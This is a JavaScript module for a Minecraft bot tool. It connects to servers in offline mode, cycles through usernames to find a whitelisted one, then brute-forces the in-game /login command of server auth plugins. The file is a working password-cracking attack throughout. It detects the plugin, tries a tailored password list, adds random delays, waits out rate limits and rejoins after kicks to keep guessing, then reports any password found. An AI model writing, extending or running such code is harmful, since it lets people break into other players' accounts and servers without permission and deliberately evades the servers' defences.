// ─── mcEngine.js ──────────────────────────────────────────────────────────────
// Handles MC bot creation, whitelist probing, and login cracking

const mineflayer = require('mineflayer');
const { getPasswords }                           = require('./passwords');
const { getBestProfile, buildSmartPasswordList } = require('./smartLogin');

const JOIN_TIMEOUT_MS    = 8000;
const JOIN_DELAY_MS      = parseInt(process.env.JOIN_DELAY_MS)   || 800;
const REJOIN_DELAY_MS    = parseInt(process.env.REJOIN_DELAY_MS) || 4000;
const LOGIN_CMD_DELAY_MS = 180;
const LOGIN_WAIT_MS      = 950;
const LOGIN_BETWEEN_MS   = 420;

// ─── Helpers ─────────────────────────────────────────────────────────────────

function sleep(ms) { return new Promise(r => setTimeout(r, ms)); }

function jitter(base, range = 150) { return base + Math.floor(Math.random() * range); }

function safeQuit(bot) {
  try { bot.quit(); } catch (_) {}
  try { bot.end();  } catch (_) {}
}

function plainText(msg) {
  try {
    if (typeof msg === 'string') return msg.toLowerCase();
    return msg.toString().toLowerCase();
  } catch { return ''; }
}

// ─── tryJoin ─────────────────────────────────────────────────────────────────

function tryJoin(host, port, username) {
  return new Promise((resolve) => {
    let done = false;
    const finish = (result) => {
      if (done) return;
      done = true;
      clearTimeout(timer);
      resolve(result);
    };

    const timer = setTimeout(() => finish({ status: 'timeout' }), JOIN_TIMEOUT_MS);

    let bot;
    try {
      bot = mineflayer.createBot({
        host,
        port:                 parseInt(port) || 25565,
        username,
        auth:                 'offline',
        version:              false,
        hideErrors:           true,
        checkTimeoutInterval: JOIN_TIMEOUT_MS,
      });
    } catch (err) {
      return finish({ status: 'error', message: err.message });
    }

    bot.once('spawn',  ()       => finish({ status: 'whitelisted', bot }));
    bot.once('kicked', (reason) => {
      const r = plainText(reason);
      safeQuit(bot);
      if (
        r.includes('whitelist') || r.includes('not whitelisted') ||
        r.includes('not on')    || r.includes("you're not") ||
        r.includes('not allowed') || r.includes('not in the whitelist')
      ) {
        finish({ status: 'not_whitelisted' });
      } else {
        finish({ status: 'kicked', reason: r });
      }
    });
    bot.once('error', (err) => finish({ status: 'error', message: err.message }));
  });
}

// ─── crackLoginSmart ─────────────────────────────────────────────────────────

async function crackLoginSmart(bot, username, opts = {}) {
  const passwords    = buildSmartPasswordList(username, getPasswords(username));
  const seenMsgs     = [];
  let attempt        = 0;
  let kicked         = false;
  let kickReason     = '';
  let detectedPlugin = null;
  let needsRegister  = false;

  const kickPromise = new Promise((res) => {
    bot.once('kicked', (reason) => { kicked = true; kickReason = plainText(reason); res(); });
    bot.once('error',  ()       => { kicked = true; res(); });
    bot.once('end',    ()       => { kicked = true; res(); });
  });

  let lastMsg = '';
  bot.on('message', (msg) => {
    const text = plainText(msg);
    lastMsg    = text;
    seenMsgs.push(text);
    if (!detectedPlugin) {
      const profile = getBestProfile(seenMsgs);
      if (profile.name !== 'Unknown/Generic') {
        detectedPlugin = profile;
        opts.onPluginDetect && opts.onPluginDetect(profile.name);
      }
    }
  });

  // Wait for initial chat messages
  await Promise.race([sleep(1500), kickPromise]);
  if (kicked) return { success: false, stopped: 'kicked', kickReason };

  const profile  = detectedPlugin || getBestProfile(seenMsgs);
  const plugName = profile.name;
  if (!detectedPlugin) opts.onPluginDetect && opts.onPluginDetect(plugName);

  // Check registration needed
  if (profile.registerSignals.some(s => seenMsgs.some(m => m.includes(s)))) {
    needsRegister = true;
    opts.onNeedRegister && opts.onNeedRegister();
  }

  while (attempt < passwords.length) {
    if (opts.isCancelled && opts.isCancelled()) return { success: false, stopped: 'cancelled', pluginName: plugName };
    if (kicked) return { success: false, stopped: 'kicked', kickReason, pluginName: plugName };

    const pw = passwords[attempt];
    attempt++;
    lastMsg = '';

    // Registration on first attempt if needed
    if (needsRegister && attempt === 1) {
      for (const cmd of profile.registerCmds(pw)) {
        if (!kicked) { try { bot.chat(cmd); } catch (_) {} }
        await sleep(LOGIN_CMD_DELAY_MS);
      }
      await Promise.race([sleep(1000), kickPromise]);
    }

    // Send login commands
    for (const cmd of profile.loginCmds(pw)) {
      if (!kicked) { try { bot.chat(cmd); } catch (_) {} }
      await sleep(jitter(LOGIN_CMD_DELAY_MS, 80));
    }

    await Promise.race([sleep(jitter(LOGIN_WAIT_MS, 200)), kickPromise]);
    if (kicked) return { success: false, stopped: 'kicked', kickReason, pluginName: plugName };

    const isSuccess = profile.successSignals.some(s   => lastMsg.includes(s));
    const isFail    = profile.failSignals.some(s       => lastMsg.includes(s));
    const throttled = profile.tooManyAttempts.some(s   => lastMsg.includes(s));
    const alreadyIn = profile.alreadyLoggedIn.some(s   => lastMsg.includes(s));
    const outcome   = isSuccess ? 'success' : isFail ? 'fail' : throttled ? 'throttled' : 'unknown';

    opts.onAttempt && opts.onAttempt(attempt, passwords.length, pw, outcome);
    if (isSuccess || alreadyIn) return { success: true, password: pw, pluginName: plugName };

    if (throttled) {
      const waitMs = 3000 + Math.random() * 2000;
      opts.onThrottled && opts.onThrottled(waitMs);
      await Promise.race([sleep(waitMs), kickPromise]);
    }

    await Promise.race([sleep(jitter(LOGIN_BETWEEN_MS, 100)), kickPromise]);
  }

  return { success: false, stopped: 'exhausted', pluginName: plugName };
}

// ─── ScanSession ─────────────────────────────────────────────────────────────

class ScanSession {
  constructor(host, port, names, callbacks) {
    this.host = host; this.port = port; this.names = names;
    this.callbacks = callbacks; this._stopped = false;
    this._stats = { checked: 0, whitelisted: null };
  }
  stop() { this._stopped = true; }
  isStopped() { return this._stopped; }

  async run() {
    const total = this.names.length;
    let idx = 0;

    const worker = async () => {
      while (idx < this.names.length && !this._stopped) {
        const username = this.names[idx++];
        const result   = await tryJoin(this.host, this.port, username);
        this._stats.checked++;
        this.callbacks.onProgress(this._stats.checked, total, username);

        if (result.status === 'whitelisted') {
          this._stopped = true;
          this._stats.whitelisted = username;
          this.callbacks.onWhitelisted(username, result.bot);
          return;
        }
        await sleep(jitter(JOIN_DELAY_MS, 200));
      }
    };

    const concurrent = parseInt(process.env.CONCURRENT_BOTS) || 2;
    await Promise.all(Array.from({ length: concurrent }, () => worker()));
    if (!this._stats.whitelisted) this.callbacks.onDone(this._stats);
  }
}

// ─── LoginSession ─────────────────────────────────────────────────────────────

class LoginSession {
  constructor(host, port, username, callbacks) {
    this.host = host; this.port = port; this.username = username;
    this.callbacks = callbacks; this._stopped = false;
  }
  stop() { this._stopped = true; }

  async run(initialBot) {
    let bot = initialBot;
    let totalTrials = 0;

    while (!this._stopped) {
      const result = await crackLoginSmart(bot, this.username, {
        onAttempt: (attempt, total, pw, outcome) => {
          totalTrials++;
          this.callbacks.onLoginAttempt(totalTrials, pw, outcome);
        },
        onPluginDetect: (name) => this.callbacks.onPluginDetect && this.callbacks.onPluginDetect(name),
        onNeedRegister: ()     => this.callbacks.onNeedRegister && this.callbacks.onNeedRegister(),
        onThrottled:    (ms)   => this.callbacks.onThrottled    && this.callbacks.onThrottled(ms),
        isCancelled:    ()     => this._stopped,
      });

      if (this._stopped) return;

      if (result.success) {
        this.callbacks.onLoginSuccess(result.password, result.pluginName, totalTrials);
        safeQuit(bot); return;
      }
      if (result.stopped === 'exhausted') {
        this.callbacks.onLoginExhausted(totalTrials);
        safeQuit(bot); return;
      }
      if (result.stopped === 'kicked') {
        this.callbacks.onKick(result.kickReason, totalTrials);
        safeQuit(bot);
        if (this._stopped) return;

        await sleep(jitter(REJOIN_DELAY_MS, 1000));
        if (this._stopped) return;

        this.callbacks.onRejoin();
        const rejoin = await tryJoin(this.host, this.port, this.username);
        if (rejoin.status === 'whitelisted') {
          bot = rejoin.bot;
        } else {
          this.callbacks.onLoginFailed(`Rejoin failed: ${rejoin.status}`);
          return;
        }
      }
    }
  }
}

// ─── ProbeSession ─────────────────────────────────────────────────────────────

/**
 * ProbeSession:
 *   1. Joins server with a given username
 *   2. Auto-detects auth plugin
 *   3. Cracks /login with smart password ordering + jitter
 *   4. Auto-rejoins if kicked mid-crack
 *   5. Reports every step via callbacks
 */
class ProbeSession {
  constructor(host, port, username, callbacks) {
    this.host = host; this.port = port; this.username = username;
    this.callbacks = callbacks; this._stopped = false;
    this._startMs = Date.now();
  }
  stop() { this._stopped = true; }
  elapsed() { return Math.floor((Date.now() - this._startMs) / 1000); }

  async _runCrack(bot) {
    let totalAttempts = 0;
    let detectedPlugin = 'Unknown';

    const result = await crackLoginSmart(bot, this.username, {
      onAttempt: (attempt, total, pw, outcome) => {
        totalAttempts = attempt;
        this.callbacks.onAttempt(attempt, total, pw, outcome);
      },
      onPluginDetect: (name) => {
        detectedPlugin = name;
        this.callbacks.onPluginDetect(name);
      },
      onNeedRegister: () => this.callbacks.onNeedRegister && this.callbacks.onNeedRegister(),
      onThrottled:    (ms) => this.callbacks.onThrottled && this.callbacks.onThrottled(ms),
      isCancelled:    () => this._stopped,
    });

    safeQuit(bot);
    return { result, totalAttempts, detectedPlugin };
  }

  async run() {
    const { host, port, username } = this;

    // Step 1: Join
    this.callbacks.onStep('join', `Connecting to \`${host}:${port}\` as \`${username}\`…`);
    const joinResult = await tryJoin(host, port, username);
    if (this._stopped) return;

    if (joinResult.status === 'not_whitelisted') {
      return this.callbacks.onFailed('not_whitelisted',
        `\`${username}\` is **not whitelisted** on \`${host}:${port}\`.`);
    }
    if (joinResult.status === 'timeout') {
      return this.callbacks.onFailed('timeout', `\`${host}:${port}\` timed out — server may be offline.`);
    }
    if (joinResult.status === 'error') {
      return this.callbacks.onFailed('error', joinResult.message);
    }
    if (joinResult.status === 'kicked') {
      return this.callbacks.onFailed('kick_on_join',
        `Kicked on join: \`${joinResult.reason}\` — can't crack without staying connected.`);
    }

    // Step 2: We're in
    this.callbacks.onJoined(username);

    // Step 3: Crack
    const { result, totalAttempts, detectedPlugin } = await this._runCrack(joinResult.bot);
    if (this._stopped) return;

    if (result.success) {
      return this.callbacks.onSuccess({
        username, host, port,
        password:   result.password,
        plugin:     result.pluginName || detectedPlugin,
        attempts:   totalAttempts,
        elapsedSec: this.elapsed(),
      });
    }

    // Kicked mid-crack → rejoin once
    if (result.stopped === 'kicked') {
      this.callbacks.onKick(result.kickReason, totalAttempts);
      if (this._stopped) return;

      await sleep(jitter(REJOIN_DELAY_MS, 1000));
      if (this._stopped) return;

      this.callbacks.onRejoin();
      const rejoin = await tryJoin(host, port, username);

      if (rejoin.status === 'whitelisted') {
        const { result: r2, totalAttempts: t2 } = await this._runCrack(rejoin.bot);
        if (this._stopped) return;

        if (r2.success) {
          return this.callbacks.onSuccess({
            username, host, port,
            password:   r2.password,
            plugin:     detectedPlugin,
            attempts:   totalAttempts + t2,
            elapsedSec: this.elapsed(),
          });
        }
      } else {
        return this.callbacks.onFailed('rejoin_failed', `Rejoin failed: ${rejoin.status}`);
      }
    }

    // All passwords exhausted
    this.callbacks.onExhausted({
      username, host, port,
      plugin:     detectedPlugin,
      attempts:   totalAttempts,
      elapsedSec: this.elapsed(),
    });
  }
}

module.exports = { tryJoin, ScanSession, LoginSession, ProbeSession };
